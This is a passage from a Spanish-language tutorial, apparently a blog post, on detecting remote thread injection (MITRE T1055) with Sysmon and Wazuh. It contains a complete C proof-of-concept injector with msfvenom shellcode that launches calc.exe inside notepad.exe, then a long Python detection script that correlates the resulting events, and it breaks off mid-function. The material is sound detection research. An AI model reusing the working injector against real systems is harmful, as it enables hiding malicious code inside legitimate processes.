     │      ├─> VirtualAllocEx() → RWX Memory
     │      │   └─> Address: 0x000001CBF67B0000
     │      │
     │      ├─> WriteProcessMemory()
     │      │
     │      └─> CreateRemoteThread()
     │          └─> Thread ID: 4940
     │              └─> Code executed in: C:\\Windows\\system32\\notepad.exe (PID: 1408)
     │
     └─> Process Terminated: C:\\Users\\mod\\Desktop\\RTI\\main.exe

Timeline (399.00 ms):
  1. Process Created: C:\\Users\\mod\\Desktop\\RTI\\main.exe
     PID: 5068
     User: DESKTOP-U3L0927\\mod
     Command: main.exe
     Parent: C:\\Windows\\System32\\cmd.exe (PID: 7360)

  2. Dangerous Access: 0X102A
     Target: C:\\Windows\\system32\\notepad.exe (PID 1408)

  3. Thread Injected: Thread ID 4940
     Start Address: 0x000001CBF67B0000

  4. Process Terminated: C:\\Users\\mod\\Desktop\\RTI\\main.exe

Hash SHA256: C861990020307DC55F75867437FF6B21257800215EBC3C6564F03A70EC52050A
MITRE ATT&CK: T1055 (Process Injection)
Severity: CRITICAL
================================================================================

2025-12-11 21:11:38 - RTI_DETECTOR: RTI Chain Detector finalizado
2025-12-11 21:11:38 - RTI_DETECTOR: ================================================================================
```

El momento que todos esperamos:

![wincident1.png](T1055/RTI-RWX-Win32/images/wincident1.png)

![wincident2.png](T1055/RTI-RWX-Win32/images/wincident2.png)

![wincidentprocesstree.png](T1055/RTI-RWX-Win32/images/wincidentprocesstree.png)
----

# The Tribe (POC 2)

![tribe.png](T1055/RTI-RWX-Win32/images/tribe.png)

Mientras que el POC 1 solo ejecutaba NOPs y terminaba el hilo, el POC 2 demuestra cómo el código inyectado puede realizar acciones adicionales desde el contexto del proceso víctima.

## Diferencias con POC 1

**Shellcode:**
- **POC 1**: Payload inofensivo
- **POC 2**: Shellcode completo de 276 bytes generado con `msfvenom` que ejecuta `calc.exe`

**Eventos adicionales:**
- **POC 1**: Genera EventID 1, 10, 8 y 5 (cadena RTI básica)
- **POC 2**: Genera los mismos eventos más un EventID 1 adicional para el proceso hijo creado por el shellcode

**Cadena de eventos completa (POC 2):**

```
EventID 1  → main.exe creado (proceso atacante)
EventID 10 → main.exe accede a notepad.exe con permisos ciertamente llamativos
EventID 8  → main.exe inyecta hilo remoto en notepad.exe
EventID 1  → calc.exe creado por notepad.exe (proceso hijo)
EventID 7  → calc.exe carga DLLs
EventID 5  → main.exe terminado
```

La diferencia más importante es el **EventID 1 adicional** que registra la creación de `calc.exe`. Este evento es importante porque muestra que el shellcode se ejecutó correctamente dentro del proceso víctima.

## Código del POC 2

El POC 2 comparte la misma estructura base que el POC 1, pero utiliza shellcode generado con `msfvenom` que ejecuta `calc.exe`:

```c
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

#define TARGET_PROCESS_NAME "notepad.exe"

DWORD find_process(const char *name) {
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    
    if (Process32First(snap, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) {
                DWORD pid = pe.th32ProcessID;
                CloseHandle(snap);
                return pid;
            }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return 0;
}

int main() {
    // msfvenom -p windows/x64/exec CMD=calc.exe -f c
    unsigned char buf[] =
        "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
        "\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
        "\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
        "\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
        "\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
        "\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
        "\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
        "\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
        "\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
        "\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
        "\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
        "\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
        "\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
        "\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
        "\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
        "\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
        "\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
        "\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
        "\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
        "\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";
    
    DWORD pid = find_process(TARGET_PROCESS_NAME);
    if (!pid) {
        printf("[-] Could not find %s\n", TARGET_PROCESS_NAME);
        return 1;
    }
    
    printf("[+] %s found with PID %lu\n", TARGET_PROCESS_NAME, pid);
    
    DWORD desiredAccess = PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD;
    HANDLE hProc = OpenProcess(desiredAccess, FALSE, pid);
    if (!hProc) {
        printf("[-] OpenProcess failed: %d\n", GetLastError());
        return 1;
    }
    
    printf("[+] OpenProcess OK\n");
    
    SIZE_T shellcode_size = sizeof(buf) - 1;
    
    LPVOID remote = VirtualAllocEx(hProc, NULL, shellcode_size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remote) {
        printf("[-] VirtualAllocEx failed: %d\n", GetLastError());
        CloseHandle(hProc);
        return 1;
    }
    
    printf("[+] Allocated RWX memory at %p\n", remote);
    
    if (!WriteProcessMemory(hProc, remote, buf, shellcode_size, NULL)) {
        printf("[-] WriteProcessMemory failed: %d\n", GetLastError());
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 1;
    }
    
    printf("[+] Wrote payload (%zu bytes)\n", shellcode_size);
    
    HANDLE hThread = CreateRemoteThread(hProc, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
    if (!hThread) {
        printf("[-] CreateRemoteThread failed: %d\n", GetLastError());
        VirtualFreeEx(hProc, remote, 0, MEM_RELEASE);
        CloseHandle(hProc);
        return 1;
    }
    
    printf("[+] Remote thread created\n");
    printf("[+] calc.exe should launch from notepad.exe\n");
    
    Sleep(1000);
    
    DWORD exit_code;
    GetExitCodeThread(hThread, &exit_code);
    printf("[+] Thread exit code: %lu (0x%lX)\n", exit_code, exit_code);
    
    CloseHandle(hThread);
    CloseHandle(hProc);
    
    ExitProcess(0);
    return 0;
}
```

**Flujo de ejecución:**

Las fases 1-5 son idénticas al POC 1:

1. **Enumeración de procesos**: Busca `notepad.exe` usando `CreateToolhelp32Snapshot`
2. **Apertura del proceso**: Solicita permisos `PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_CREATE_THREAD`
3. **Asignación de memoria**: Reserva memoria RWX con `VirtualAllocEx`
4. **Escritura del shellcode**: Escribe el shellcode completo (276 bytes) en lugar de los 5 bytes del POC 1
5. **Creación del hilo remoto**: Crea el hilo remoto con `CreateRemoteThread`

**Configuración de Sysmon:**

Antes de compilar y ejecutar el POC 2, debemos asegurarnos de que Sysmon capture EventID 1 para `calc.exe`. Agrega la siguiente regla en la sección de includes de EventID 1 en `sysmonconfig.xml`:

```xml
<OriginalFileName name="technique_id=T1055,technique_name=Process Injection - Child Process" condition="is">calc.exe</OriginalFileName>
```

Ejecutamos el POC-2:

![poc2ex.png](T1055/RTI-RWX-Win32/images/poc2ex.png)

![poc2evtx.png](T1055/RTI-RWX-Win32/images/poc2evtx.png)

![poc2evtx2.png](T1055/RTI-RWX-Win32/images/poc2evtx2.png)

Una vez ejecutado el POC, observaremos que los eventos EventID 1, 10 y 8 del proceso atacante son idénticos al POC 1. La diferencia aparece con el **EventID 1 adicional** que registra la creación del proceso hijo.


**EventID 1 (ProcessCreate) - Proceso hijo:**

```c
Process Create:
RuleName: technique_id=T1055,technique_name=Process Injection - Child Process
UtcTime: 2025-12-13 14:03:42.785
ProcessGuid: {88dd07be-723e-693d-b30c-000000000c00}
ProcessId: 5828
Image: C:\Windows\System32\calc.exe
FileVersion: 10.0.19041.1 (WinBuild.160101.0800)
Description: Windows Calculator
Product: Microsoft® Windows® Operating System
Company: Microsoft Corporation
OriginalFileName: CALC.EXE
CommandLine: calc.exe
CurrentDirectory: C:\Users\mod\
User: DESKTOP-U3L0927\mod
LogonGuid: {88dd07be-266a-693b-8c11-120000000000}
LogonId: 0x12118C
TerminalSessionId: 1
IntegrityLevel: Medium
Hashes: SHA1=ED13AF4A0A754B8DAEE4929134D2FF15EBE053CD,MD5=5DA8C98136D98DFEC4716EDD79C7145F,SHA256=58189CBD4E6DC0C7D8E66B6A6F75652FC9F4AFC7CE0EBA7D67D8C3FEB0D5381F,IMPHASH=8EEAA9499666119D13B3F44ECD77A729
ParentProcessGuid: {88dd07be-7234-693d-b10c-000000000c00}
ParentProcessId: 7108
ParentImage: C:\Windows\System32\notepad.exe
ParentCommandLine: "C:\Windows\system32\notepad.exe" 
ParentUser: DESKTOP-U3L0927\mod
```

**Importancia para la detección:**

Este evento es crucial porque demuestra que:

1. El shellcode se ejecutó correctamente dentro del proceso víctima (`notepad.exe`)
2. Las acciones posteriores (como crear procesos hijos) aparecen como si fueran realizadas por el proceso víctima, no por el atacante
3. Permite detectar la ejecución del shellcode incluso cuando el proceso atacante ya ha terminado

Pero claro ... ¿como detectamos este "nuevo" comportamiento en Wazuh ?

Para detectar procesos hijos creados por el shellcode inyectado, el script de Active Response se extiende con funcionalidades adicionales. La detección se basa en correlación temporal y de GUIDs, sin depender de nombres de procesos específicos, ya que el atacante puede usar cualquier ejecutable.

**Funcionalidades añadidas:**

1. **Detección de procesos hijos (EventID 1)**
2. **Filtrado de falsos positivos** Excluye procesos del sistema conocidos (werfault.exe, svchost.exe, etc.) que podrían ser detectados erróneamente.
3. **Correlación genérica**: No depende de nombres de procesos específicos, sino de la relación padre-hijo mediante `processGuid` y la correlación temporal.
4. **Integración en funciones existentes**: Las funciones `generate_process_tree()`, `generate_alert_summary()` y `save_detection_json()` ahora aceptan y procesan información de procesos hijos, mostrándolos en el árbol de procesos, en el resumen de alertas y guardándolos en el JSON de detecciones.

```python
#!/usr/bin/env python3

import json
import sys
import os
import fcntl
from collections import defaultdict
from datetime import datetime, timedelta

LOG_FILE = "/var/ossec/logs/active-responses.log"
ALERTS_FILE = "/var/ossec/logs/alerts/alerts.json"
DETECTIONS_FILE = "/var/ossec/logs/rti_detections.json"
LOCK_FILE = "/var/ossec/logs/rti_detector.lock"
LOOKBACK_MINUTES = 1

def log_message(msg):
    try:
        with open(LOG_FILE, "a") as f:
            timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            f.write(f"{timestamp} - RTI_DETECTOR: {msg}\n")
    except Exception as e:
        print(f"ERROR LOGGING: {e}", file=sys.stderr)


def acquire_lock():
    try:
        lock_fd = os.open(LOCK_FILE, os.O_CREAT | os.O_WRONLY)
        fcntl.flock(lock_fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        return lock_fd
    except (IOError, OSError):
        log_message("Otra instancia ya está ejecutándose, saliendo...")
        return None


def release_lock(lock_fd):
    try:
        if lock_fd:
            fcntl.flock(lock_fd, fcntl.LOCK_UN)
            os.close(lock_fd)
            if os.path.exists(LOCK_FILE):
                os.remove(LOCK_FILE)
    except:
        pass


def parse_utc_time(utc_str):
    try:
        return datetime.strptime(utc_str, "%Y-%m-%d %H:%M:%S.%f")
    except:
        try:
            return datetime.strptime(utc_str, "%Y-%m-%d %H:%M:%S")
        except:
            return None


def read_stdin():
    try:
        input_str = sys.stdin.readline().rstrip()

        debug_file = "/tmp/rti_stdin_debug.txt"
        try:
            with open(debug_file, "w") as f:
                f.write(input_str)
        except:
            pass

        if not input_str:
            return None

        data = json.loads(input_str)
        return data

    except json.JSONDecodeError as e:
        log_message(f"Error parseando JSON: {str(e)}")
        log_message(f"JSON line: {e.lineno}, column: {e.colno}")
        log_message(f"Guardado en {debug_file}")
        return None
    except Exception as e:
        log_message(f"Error leyendo STDIN: {type(e).__name__}: {str(e)}")
        return None




def get_recent_events(lookback_minutes=5):
    events = []
    cutoff_time = datetime.now() - timedelta(minutes=lookback_minutes)

    try:
        if not os.path.exists(ALERTS_FILE):
            log_message(f"Error: {ALERTS_FILE} no encontrado")
            return events

        with open(ALERTS_FILE, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                try:
                    event = json.loads(line)
                    timestamp_str = event.get("timestamp", "")
                    if timestamp_str:
                        event_time = datetime.strptime(timestamp_str[:19], "%Y-%m-%dT%H:%M:%S")
                        if event_time >= cutoff_time:
                            events.append(event)
                except json.JSONDecodeError:
                    continue

        return events

    except Exception as e:
        log_message(f"Error leyendo alerts.json: {str(e)}")
        return []


def detect_rti_chain(events):
    process_chains = defaultdict(lambda: {"create": None, "access": None, "thread": None, "terminate": None})
    dangerous_access = ["0x1fffff", "0x102a", "0x120a", "0x142a"]

    for event in events:
        try:
            rule_id = event.get("rule", {}).get("id")
            if rule_id not in ["110001", "110002", "110003", "110004"]:
                continue

            eventdata = event.get("data", {}).get("win", {}).get("eventdata", {})
            system = event.get("data", {}).get("win", {}).get("system", {})
            event_id = system.get("eventID")
            agent_data = event.get("agent", {})

            if not event_id:
                continue

            if event_id == "1":
                guid = eventdata.get("processGuid")
                if guid:
                    process_chains[guid]["create"] = {
                        "image": eventdata.get("image"),
                        "commandLine": eventdata.get("commandLine"),
                        "parentImage": eventdata.get("parentImage"),
                        "parentCommandLine": eventdata.get("parentCommandLine"),
                        "currentDirectory": eventdata.get("currentDirectory"),
                        "user": eventdata.get("user"),
                        "integrityLevel": eventdata.get("integrityLevel"),
                        "hashes": eventdata.get("hashes"),
                        "parentProcessId": eventdata.get("parentProcessId"),
                        "utc_time": parse_utc_time(eventdata.get("utcTime")),
                        "processId": eventdata.get("processId"),
                        "agent_name": agent_data.get("name"),
                        "agent_id": agent_data.get("id"),
                        "agent_ip": agent_data.get("ip")
                    }

            elif event_id == "10":
                granted = eventdata.get("grantedAccess", "").lower()
                if any(dangerous in granted for dangerous in dangerous_access):
                    source_guid = eventdata.get("sourceProcessGUID")
                    if source_guid:
                        process_chains[source_guid]["access"] = {
                            "target_guid": eventdata.get("targetProcessGUID"),
                            "target_image": eventdata.get("targetImage"),
                            "target_processId": eventdata.get("targetProcessId"),
                            "granted_access": granted,
                            "call_trace": eventdata.get("callTrace"),
                            "source_image": eventdata.get("sourceImage"),
                            "source_processId": eventdata.get("sourceProcessId"),
                            "target_user": eventdata.get("targetUser"),
                            "utc_time": parse_utc_time(eventdata.get("utcTime"))
                        }

            elif event_id == "8":
                source_guid = eventdata.get("sourceProcessGuid")
                if source_guid:
                    process_chains[source_guid]["thread"] = {
                        "target_guid": eventdata.get("targetProcessGuid"),
                        "target_image": eventdata.get("targetImage"),
                        "target_processId": eventdata.get("targetProcessId"),
                        "new_thread_id": eventdata.get("newThreadId"),
                        "start_address": eventdata.get("startAddress"),
                        "source_image": eventdata.get("sourceImage"),
                        "source_processId": eventdata.get("sourceProcessId"),
                        "utc_time": parse_utc_time(eventdata.get("utcTime"))
                    }

            elif event_id == "5":
                guid = eventdata.get("processGuid")
                if guid:
                    process_chains[guid]["terminate"] = {
                        "image": eventdata.get("image"),
                        "utc_time": parse_utc_time(eventdata.get("utcTime")),
                        "processId": eventdata.get("processId"),
                        "user": eventdata.get("user")
                    }

        except Exception as e:
            log_message(f"Error procesando evento: {str(e)}")
            continue

    complete_chains = {}

    for guid, chain in process_chains.items():
        if all([chain["create"], chain["access"], chain["thread"], chain["terminate"]]):
            times = [chain["create"]["utc_time"], chain["access"]["utc_time"],
                     chain["thread"]["utc_time"], chain["terminate"]["utc_time"]]
            if None not in times and times == sorted(times):
                complete_chains[guid] = chain
        elif all([chain["create"], chain["access"], chain["thread"]]):
            times = [chain["create"]["utc_time"], chain["access"]["utc_time"],
                     chain["thread"]["utc_time"]]
            if None not in times and times == sorted(times):
                complete_chains[guid] = chain


    return complete_chains


def find_child_processes(rti_chains, lookback_minutes=1):
    child_processes = {}
    cutoff_time = datetime.now() - timedelta(minutes=lookback_minutes)

    excluded_processes = [
        "werfault.exe",
        "wermgr.exe",
        "dwm.exe",
        "csrss.exe",
        "winlogon.exe",
        "services.exe",
        "lsass.exe",
        "svchost.exe",
        "explorer.exe",
        "taskhost.exe",
        "taskhostw.exe",
        "conhost.exe",
        "audiodg.exe",
        "sihost.exe",
        "runtimebroker.exe",
        "dllhost.exe",
        "backgroundtaskhost.exe",
    ]

    all_events = []
    try:
        if os.path.exists(ALERTS_FILE):
            with open(ALERTS_FILE, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    try:
                        event = json.loads(line)
                        timestamp_str = event.get("timestamp", "")
                        if timestamp_str:
                            event_time = datetime.strptime(timestamp_str[:19], "%Y-%m-%dT%H:%M:%S")
                            if event_time >= cutoff_time:
                                all_events.append(event)
                    except:
                        continue
    except Exception as e:
        log_message(f"Error leyendo eventos para buscar procesos hijos: {str(e)}")
        return child_processes


    for guid, chain in rti_chains.items():
        target_guid = None
        thread_time = None

        if chain.get('thread'):
            target_guid = chain['thread'].get('target_guid')
            thread_time = chain['thread'].get('utc_time')
        elif chain.get('access'):
            target_guid = chain['access'].get('target_guid')

        if not target_guid or not thread_time:
            continue

        children = []
        eventid7_candidates = []

        for event in all_events:
            try:
                eventdata = event.get("data", {}).get("win", {}).get("eventdata", {})
                system = event.get("data", {}).get("win", {}).get("system", {})
                event_id = system.get("eventID")

                if event_id == "1":
                    parent_guid = eventdata.get("parentProcessGuid")
                    event_time = parse_utc_time(eventdata.get("utcTime"))

                    if parent_guid == target_guid and event_time and thread_time:
                        if event_time >= thread_time:
                            image_path = eventdata.get("image", "")
                            image_path_lower = image_path.lower() if image_path else ""
                            normalized_path = image_path_lower.replace('\\', '/')
                            image_name = os.path.basename(normalized_path) if normalized_path else ""

                            if image_name in excluded_processes:
                                continue
                            children.append({
                                "image": eventdata.get("image"),
                                "commandLine": eventdata.get("commandLine"),
                                "processId": eventdata.get("processId"),
                                "processGuid": eventdata.get("processGuid"),
                                "utc_time": event_time,
                                "user": eventdata.get("user"),
                                "hashes": eventdata.get("hashes")
                            })
                elif event_id == "7":
                    process_guid = eventdata.get("ProcessGuid") or eventdata.get("processGuid")
                    process_image = (eventdata.get("Image") or eventdata.get("image") or "").lower()
                    utc_time_str = eventdata.get("UtcTime") or eventdata.get("utcTime")
                    event_time = parse_utc_time(utc_time_str) if utc_time_str else None

                    if event_time and thread_time and event_time >= thread_time:
                        if process_guid != target_guid:
                            image_path_lower = process_image
                            normalized_path = image_path_lower.replace('\\', '/')
                            image_name = os.path.basename(normalized_path) if normalized_path else ""
                            if image_name not in excluded_processes:
                                process_image_orig = eventdata.get("Image") or eventdata.get("image") or "N/A"
                                eventid7_candidates.append({
                                    "process_guid": process_guid,
                                    "image": process_image_orig,
                                    "processId": eventdata.get("ProcessId") or eventdata.get("processId") or "N/A",
                                    "image_loaded": eventdata.get("ImageLoaded") or eventdata.get("imageLoaded") or "N/A",
                                    "utc_time": event_time,
                                    "user": eventdata.get("User") or eventdata.get("user") or "N/A"
                                })
            except Exception as e:
                log_message(f"Error procesando evento para procesos hijos: {str(e)}")
                continue

        if len(children) == 0 and eventid7_candidates:
            max_time_after_injection = timedelta(seconds=10)
            valid_candidates = []

            for candidate in eventid7_candidates:
                time_diff = candidate['utc_time'] - thread_time
                if time_diff <= max_time_after_injection and time_diff.total_seconds() >= 0:
                    valid_candidates.append(candidate)

            if valid_candidates:
                for candidate in valid_candidates:
                    children.append({
                        "image": candidate['image'],
                        "commandLine": f"{candidate['image']} (detectado vía EventID 7 - EventID 1 no disponible, correlacionado con RTI)",
                        "processId": candidate['processId'],
                        "processGuid": candidate['process_guid'],
                        "utc_time": candidate['utc_time'],
                        "user": candidate['user'],
                        "hashes": "N/A (detectado vía EventID 7)",
                        "detection_method": "EventID 7 (ImageLoaded) - correlacionado con RTI"
                    })


        if children:
            child_processes[guid] = children

    return child_processes


def generate_process_tree(chain, child_processes=None):
    parent_image = chain['create'].get('parentImage', 'N/A')
    parent_pid = chain['create'].get('parentProcessId', 'N/A')
    parent_cmd = chain['create'].get('parentCommandLine', 'N/A')
    if len(parent_cmd) > 60:
        parent_cmd = parent_cmd[:57] + "..."

    malicious_image = chain['create'].get('image', 'N/A')
    malicious_pid = chain['create'].get('processId', 'N/A')
    malicious_cmd = chain['create'].get('commandLine', 'N/A')
    if len(malicious_cmd) > 60:
        malicious_cmd = malicious_cmd[:57] + "..."

    target_image = chain['access'].get('target_image', 'N/A')
    target_pid = chain['access'].get('target_processId', 'N/A')

    tree = f"""Process Tree:
{parent_image} (PID: {parent_pid})
  └─ {parent_cmd}
     │
     ├─> {malicious_image} (PID: {malicious_pid}) [MALICIOUS]
     │   └─ {malicious_cmd}
     │      │
     │      ├─> OpenProcess({chain['access'].get('granted_access', 'N/A').upper()})
     │      │   └─> Target: {target_image} (PID: {target_pid}) [VICTIM]
     │      │
     │      ├─> VirtualAllocEx() → RWX Memory
     │      │   └─> Address: {chain['thread'].get('start_address', 'N/A')}
     │      │
     │      ├─> WriteProcessMemory()
     │      │
     │      └─> CreateRemoteThread()
     │          └─> Thread ID: {chain['thread'].get('new_thread_id', 'N/A')}
     │              └─> Code executed in: {target_image} (PID: {target_pid})"""

    if child_processes:
        for child in child_processes:
            child_image = child.get('image', 'N/A')
            child_pid = child.get('processId', 'N/A')
            child_cmd = child.get('commandLine', 'N/A')
            if len(child_cmd) > 60:
                child_cmd = child_cmd[:57] + "..."
            tree += f"""
     │              │
     │              └─> Child Process Created: {child_image} (PID: {child_pid}) [SHELLCODE EXECUTED]
     │                  └─ {child_cmd}"""

    if chain.get('terminate'):
        tree += f"""
     │
     └─> Process Terminated: {chain['terminate'].get('image', 'N/A')}"""

    return tree


def generate_alert_summary(guid, chain, child_processes=None):
    t_create = chain['create']['utc_time']

    if chain.get('terminate'):
        t_terminate = chain['terminate']['utc_time']
        duration_ms = (t_terminate - t_create).total_seconds() * 1000
        duration_text = f"{duration_ms:.2f} ms"
    else:
        t_thread = chain['thread']['utc_time']
        duration_ms = (t_thread - t_create).total_seconds() * 1000
        duration_text = f"{duration_ms:.2f} ms"

    hashes = chain['create'].get('hashes', '')
    sha256 = "N/A"
    if 'SHA256=' in hashes:
        sha256 = hashes.split('SHA256=')[1].split(',')[0]

    process_tree = generate_process_tree(chain, child_processes)

    summary = f"""
{'='*80}
RTI CHAIN DETECTED - CRITICAL ALERT
{'='*80}
Agent: {chain['create']['agent_name']} ({chain['create']['agent_ip']})
Process GUID: {guid}

{process_tree}

Timeline ({duration_text}):
  1. Process Created: {chain['create']['image']}
     PID: {chain['create']['processId']}
     User: {chain['create']['user']}
     Command: {chain['create']['commandLine']}
     Parent: {chain['create'].get('parentImage', 'N/A')} (PID: {chain['create'].get('parentProcessId', 'N/A')})

  2. Dangerous Access: {chain['access']['granted_access'].upper()}
     Target: {chain['access']['target_image']} (PID {chain['access']['target_processId']})

  3. Thread Injected: Thread ID {chain['thread']['new_thread_id']}
     Start Address: {chain['thread']['start_address']}"""

    if child_processes:
        summary += f"""

  CHILD PROCESSES CREATED BY INJECTED CODE ({len(child_processes)}):"""
        for i, child in enumerate(child_processes, 1):
            child_hashes = child.get('hashes', '')
            child_sha256 = "N/A"
            if 'SHA256=' in child_hashes:
                child_sha256 = child_hashes.split('SHA256=')[1].split(',')[0]
            summary += f"""
     {i}. {child.get('image', 'N/A')} (PID: {child.get('processId', 'N/A')})
        Command: {child.get('commandLine', 'N/A')}
        User: {child.get('user', 'N/A')}
        SHA256: {child_sha256}"""

    if chain.get('terminate'):
        summary += f"""

  4. Attacker Process Terminated: {chain['terminate']['image']} (PID: {chain['terminate'].get('processId', 'N/A')})
     Termination Time: {chain['terminate']['utc_time']}"""
    else:
        summary += f"""

  4. Attacker Process Status: {chain['create']['image']} (PID: {chain['create']['processId']}) still running"""

    summary += f"""

Hash SHA256: {sha256}
MITRE ATT&CK: T1055 (Process Injection)
Severity: CRITICAL
{'='*80}
"""
    return summary


def save_detection_json(guid, chain, agent_info=None, child_processes=None):
    try:
        existing_guids = set()
        if os.path.exists(DETECTIONS_FILE):
            try:
                with open(DETECTIONS_FILE, "r") as f:
                    for line in f:
                        try:
                            detection = json.loads(line)
                            existing_guids.add(detection.get('guid'))
                        except:
                            continue
            except Exception as e:
                log_message(f"Error leyendo detecciones existentes: {str(e)}")

        if guid in existing_guids:
            return False

        t_create = chain['create']['utc_time']
        if chain.get('terminate'):
            t_terminate = chain['terminate']['utc_time']
            duration_ms = (t_terminate - t_create).total_seconds() * 1000
        else:
            t_thread = chain['thread']['utc_time']
            duration_ms = (t_thread - t_create).total_seconds() * 1000

        hashes = chain['create'].get('hashes', '')
        sha256 = "N/A"
        if 'SHA256=' in hashes:
            sha256 = hashes.split('SHA256=')[1].split(',')[0]

        if agent_info:
            agent_name = agent_info.get('name', chain['create']['agent_name'])
            agent_id = agent_info.get('id', chain['create'].get('agent_id', ''))
            agent_ip = agent_info.get('ip', chain['create']['agent_ip'])
        else:
            agent_name = chain['create']['agent_name']
            agent_id = chain['create'].get('agent_id', '')
            agent_ip = chain['create']['agent_ip']

        process_tree = generate_process_tree(chain, child_processes)

        detection = {
            "alert_type": "RTI_CHAIN_DETECTED",
            "guid": guid,
            "timestamp": datetime.now().isoformat(),
            "severity": "CRITICAL",
            "agent_name": agent_name,
            "agent_id": str(agent_id),
            "agent_ip": agent_ip,
            "parent_process_image": chain['create'].get('parentImage', 'N/A'),
            "parent_process_pid": str(chain['create'].get('parentProcessId', 'N/A')),
            "parent_process_command": chain['create'].get('parentCommandLine', 'N/A'),
            "malicious_process_image": chain['create']['image'],
            "malicious_process_pid": str(chain['create']['processId']),
            "malicious_process_command": chain['create']['commandLine'],
            "malicious_process_user": chain['create']['user'],
            "malicious_process_sha256": sha256,
            "target_process_image": chain['access']['target_image'],
            "target_process_pid": str(chain['access']['target_processId']),
            "process_tree": process_tree,
            "rti_agent_name": agent_name,
            "rti_agent_id": str(agent_id),
            "rti_agent_ip": agent_ip,
            "injection_access_rights": chain['access']['granted_access'],
            "injection_thread_id": str(chain['thread']['new_thread_id']),
            "injection_start_address": chain['thread']['start_address'],
            "attack_technique": "Remote Thread Injection",
            "attack_mitre_id": "T1055",
            "attack_duration_ms": str(round(duration_ms, 2)),
            "process_terminated": "yes" if chain.get('terminate') else "no",
            "child_processes_count": str(len(child_processes)) if child_processes else "0"
        }

        if child_processes:
            for i, child in enumerate(child_processes, 1):
                child_hashes = child.get('hashes', '')
                child_sha256 = "N/A"
                if 'SHA256=' in child_hashes:
                    child_sha256 = child_hashes.split('SHA256=')[1].split(',')[0]
                detection[f"child_process_{i}_image"] = child.get('image', 'N/A')
                detection[f"child_process_{i}_pid"] = str(child.get('processId', 'N/A'))
                detection[f"child_process_{i}_command"] = child.get('commandLine', 'N/A')
                detection[f"child_process_{i}_sha256"] = child_sha256
                detection[f"child_process_{i}_user"] = child.get('user', 'N/A')
                detection[f"child_process_{i}_guid"] = child.get('processGuid', 'N/A')

        with open(DETECTIONS_FILE, "a+") as f:
            fcntl.flock(f.fileno(), fcntl.LOCK_EX)
            try:
                f.seek(0, os.SEEK_SET)
                current_content = f.read()

                if guid in current_content:
                    for line in current_content.split('\n'):
                        if line.strip():
                            try:
                                existing_detection = json.loads(line)
                                if existing_detection.get('guid') == guid:
                                    fcntl.flock(f.fileno(), fcntl.LOCK_UN)
                                    return False
                            except:
                                continue

                f.seek(0, os.SEEK_END)
                f.write(json.dumps(detection) + "\n")
                f.flush()
            finally:
                fcntl.flock(f.fileno(), fcntl.LOCK_UN)

        return True

    except Exception as e:
        log_message(f"Error guardando JSON: {str(e)}")
        import traceback
        log_message(f"Traceback: {traceback.format_exc()}")
        return False


def main():
    lock_fd = acquire_lock()
    if not lock_fd:
        sys.exit(0)

    try:
        stdin_data = read_stdin()
        if not stdin_data:
            sys.exit(1)

        command = stdin_data.get("command", "")
        if command != "add":
            sys.exit(0)

        alert = stdin_data.get("parameters", {}).get("alert", {})
        agent_info = {
            "name": alert.get("agent", {}).get("name", ""),
            "id": alert.get("agent", {}).get("id", ""),
            "ip": alert.get("agent", {}).get("ip", "")
        }


        trigger_guid = None
        try:
            eventdata = alert.get("data", {}).get("win", {}).get("eventdata", {})
            trigger_guid = eventdata.get("sourceProcessGuid") or eventdata.get("processGuid")
        except:
            pass

        recent_events = get_recent_events(lookback_minutes=LOOKBACK_MINUTES)
        if not recent_events:
            sys.exit(0)

        rti_chains = detect_rti_chain(recent_events)


        if rti_chains:
            log_message(f"ALERTA: {len(rti_chains)} cadena(s) RTI detectada(s)")

            child_processes_dict = find_child_processes(rti_chains, lookback_minutes=LOOKBACK_MINUTES)
            if not child_processes_dict:
                child_processes_dict = {}

            for guid, chain in rti_chains.items():
